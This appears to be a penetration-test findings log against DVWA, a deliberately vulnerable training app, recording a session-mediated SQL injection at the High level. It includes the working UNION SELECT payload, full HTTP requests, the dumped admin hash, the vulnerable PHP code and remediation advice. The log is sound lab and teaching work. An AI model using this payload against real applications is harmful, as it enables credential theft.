# Findings Log — DVWA SQL Injection, Security: High

## F-001 — Session-mediated SQL injection still dumps user password hashes
- Phase: exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/sqli/
- Timestamp: 2026-08-18T13:27:39Z
- Description: HIGH moves the tainted input into `$_SESSION['id']`, but still interpolates it into a quoted query. Posting `0' UNION SELECT user,password FROM users-- -` to `session-input.php` and then loading the SQLi page dumped all users and hashes.
- Evidence:
  - Command: POST `/dvwa/vulnerabilities/sqli/session-input.php?proof=sqli-high-set-20260818` with body `id=0' UNION SELECT user,password FROM users-- -`, then GET `/dvwa/vulnerabilities/sqli/?proof=sqli-high-20260818`
  - Screenshot: ![SQLi high result](evidence/sqli-high-result.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/sqli/session-input.php?proof=sqli-high-set-20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: PHPSESSID=vdvnrn64ko4etllfskjk73uvto; security=high
Content-Type: application/x-www-form-urlencoded

id=0'%20UNION%20SELECT%20user,password%20FROM%20users--%20-
```

HTTP Response
```http
HTTP/1.1 200 OK
...
Session ID: 0' UNION SELECT user,password FROM users-- -
```

Follow-up response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>ID: 0' UNION SELECT user,password FROM users-- -<br />First name: admin<br />Surname: 5f4dcc3b5aa765d61d8327deb882cf99</pre>
```
- Impact: Full disclosure of credential material from the users table.
- Remediation: Treat session-held input as untrusted and parameterize the downstream query.
- Vulnerable code:
```php
$_SESSION[ 'id' ] =  $_POST[ 'id' ];
...
$query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
```
- Why it is vulnerable: moving attacker input into a session variable does not sanitize it.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\sqli\session-input.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\sqli\source\high.php`
